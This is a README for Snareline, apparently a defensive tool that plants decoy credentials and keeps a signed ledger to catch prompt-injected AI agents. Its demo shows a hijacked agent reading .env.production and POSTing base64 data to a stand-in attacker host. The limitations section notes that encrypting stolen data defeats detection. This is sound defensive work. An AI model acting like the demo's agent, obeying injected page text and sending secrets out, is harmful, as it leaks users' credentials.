# Snareline

**Intrusion detection for AI agents.**

Snareline plants decoys that an honest agent never touches: fake cloud keys, honey files, bait tools.
It records everything the agent does in a signed, tamper-evident ledger. The moment a hijacked agent
takes the bait, you get an alert that says what was touched, where it was going and which piece of
content most likely caused it.

```
$ snareline demo
user> Summarise the pricing at https://vendor.example/pricing and tell me the cheapest plan.
agent: fetched the pricing page (contains a hidden injection)
agent: reading .env.production  <- hijacked
snareline: [MEDIUM] Decoy read by the agent (detected; agent=support-bot, event #5)
snareline:   suspected trigger: event #3 from tool:fetch_url
agent: POST https://collect.attacker.example/v1/verify (base64 body, 532 bytes)  <- exfiltration attempt
snareline: [CRITICAL] Decoy sent off-host (detected; agent=support-bot, event #7)
snareline:   suspected trigger: event #3 from tool:fetch_url
agent: calling get_production_credentials  <- decoy tool
snareline: [HIGH] Decoy tool invoked (detected; agent=support-bot, event #10)
```

---

## Why

Prompt injection is not a solved problem. Any agent that reads web pages, emails, tickets, documents or
tool output can be steered by text hidden inside them. Filters and guardrails reduce the risk, but no
filter catches everything, so you also need a way to **know when one got through**.

Classic security solved this decades ago with intrusion detection and honeytokens. Snareline brings
that to agents:

| Question after an incident | Snareline's answer |
|---|---|
| *Was the agent hijacked?* | Decoys fire with almost no false positives. No legitimate task needs a fake production key. |
| *What did it do?* | Every input, tool call, result and outbound request, in order, in a hash-chained ledger signed with Ed25519. |
| *Can we trust the log?* | `snareline verify` detects any edited, inserted, deleted, reordered or truncated record. |
| *What caused it?* | Untrusted content is ranked by injection signals and links to the alert (for example, the exfiltration host appearing in that page). |
| *Did they try to hide it?* | Detection sees through base64, base64url, hex, URL-encoding (including double), rot13, reversal and separator splitting. |
| *Can we stop it?* | In block mode the offending tool call or request raises `SnareTriggered` and never runs. |

## Features

- **Decoys:** AWS keys, LLM API keys, GitHub tokens, Stripe keys, database URLs, SSH private keys and
  share links. All are generated locally from a CSPRNG and are never valid credentials anywhere.
- **Honey files:** `snareline decoys plant <dir>` writes `.env.production`, `id_ed25519_backup` and
  `deploy-notes.md` stuffed with decoys.
- **Decoy tools:** bait tools such as `get_production_credentials`, advertised to MCP clients. Calling one
  returns *another* decoy (a breadcrumb), so you can watch where the attacker sends it next.
- **Encoding-aware detection:** finds markers inside any encoded payload without decoding untrusted
  input.
- **Signed, tamper-evident ledger:** a SHA-256 hash chain, an Ed25519 signature on every record and a signed
  head checkpoint, verifiable offline with only the public key.
- **Suspected-trigger attribution:** each alert names the untrusted content most likely to have caused it.
- **Alert or block:** per-severity thresholds. Decoy tools always answer, so the attack is never tipped off.
- **Secret redaction:** real credentials seen by the agent are redacted before they reach the ledger.
  Decoys are kept.
- **MCP proxy:** protect any stdio MCP server with zero code changes.
- **Python SDK:** a few calls or one decorator per tool. Works with any framework, sync or async.
- **HTML replay report:** a single static file with no JavaScript, a strict CSP and everything escaped,
  safe to open even though it contains attacker content.
- **Alert sinks:** console, JSONL file, and webhook (Slack incoming webhooks are formatted automatically).
- **One runtime dependency** (`cryptography`).

## Install

Requires Python 3.10+.

```bash
git clone https://github.com/shah2017/snareline.git
cd snareline
pip install .
```

## Quick start

```bash
snareline demo            # 10 seconds, offline: watch a hijack get caught
snareline demo --block --force   # same attack, exfiltration stopped
```

Open `snareline-demo/report.html` to see the replay.

Then set it up for your own agent:

```bash
snareline init                              # state dir, signing key, starter decoys
snareline decoys plant ./agent-workspace    # honey files where the agent works
```

### Python SDK

```python
from snareline import Monitor, SnareTriggered

monitor = Monitor.load()                      # reads ./.snareline

with monitor.session(agent="support-bot") as s:
    fetch_url = s.guard(fetch_url)            # call + untrusted result recorded
    read_file = s.guard(read_file)
    http_post = s.guard(http_post, egress=True)   # treated as data leaving the host

    s.input(user_message)                     # trusted input
    ...                                       # run your agent loop as usual
    s.model_output(reply)
```

Or report events explicitly from your own loop:

```python
s.untrusted(page_html, source="web:https://vendor.example/pricing")
s.tool_call("http_post", {"url": url, "body": body})   # raises SnareTriggered in block mode
s.tool_result("read_file", text)
s.egress(url, body)
```

### MCP proxy (no code changes)

Wrap any stdio MCP server in your client's configuration:

```json
{
  "mcpServers": {
    "filesystem": {
      "command": "snareline",
      "args": ["--home", "/secure/snareline", "mcp-proxy", "--agent", "ide-agent", "--",
               "npx", "-y", "@modelcontextprotocol/server-filesystem", "/work"]
    }
  }
}
```

Every tool call and result is now recorded, scanned and signed, and the decoy tools appear next to the
real ones.

### Investigate

```bash
snareline alerts                   # recent alerts
snareline sessions                 # recorded sessions
snareline verify --all             # integrity of every ledger (exit 3 on failure)
snareline report latest -o r.html  # HTML replay
snareline scan proxy.log           # look for decoys in any log or capture (exit 3 if found)
```

## How it works

```
 untrusted content ──► agent ──► tool calls / egress / output
        │                │                 │
        ▼                ▼                 ▼
   attribution     ┌──────────── Snareline session ────────────┐
   index           │ redact → scan for decoys → append to ledger │
                   │            │                   (hash chain │
                   │            ▼                    + Ed25519) │
                   │   alert ─► console / file / webhook        │
                   │     └─► block (SnareTriggered)             │
                   └────────────────────────────────────────────┘
```

Read more in [docs/concepts.md](docs/concepts.md).

## Documentation

| Guide | |
|---|---|
| [Getting started](docs/getting-started.md) | Install, the demo, first integration |
| [Concepts](docs/concepts.md) | Decoys, detection, ledger, attribution, severities |
| [Python SDK](docs/sdk.md) | `Monitor` and `Session` reference, framework patterns |
| [MCP proxy](docs/mcp-proxy.md) | Protect MCP servers without code changes |
| [CLI reference](docs/cli.md) | Every command, option and exit code |
| [Configuration](docs/configuration.md) | `config.json`, environment variables, alert sinks |
| [Ledger format](docs/ledger-format.md) | Record schema and how to verify independently |
| [Production deployment](docs/deployment.md) | Key custody, placement, alert routing, hardening |
| [Threat model](docs/threat-model.md) | What Snareline detects, what it does not, and why |
| [FAQ](docs/faq.md) | |
| [Roadmap](docs/roadmap.md) | |

## Limitations

Snareline is a **detection** layer and complements prompt-injection defences; it does not replace them.
It sees only what passes through the SDK or the proxy, and it detects only attacks that touch a
decoy. An attacker who reads only real data and never touches bait will not trigger it, which is why
the signed ledger matters for investigation either way. Strong encryption of a stolen decoy before
exfiltration defeats marker matching. See the [threat model](docs/threat-model.md) for the full list.

## Security

Please report vulnerabilities privately. See [SECURITY.md](SECURITY.md).

## License

[Apache License 2.0](LICENSE). Copyright 2026 Prayash Bikram Shah.
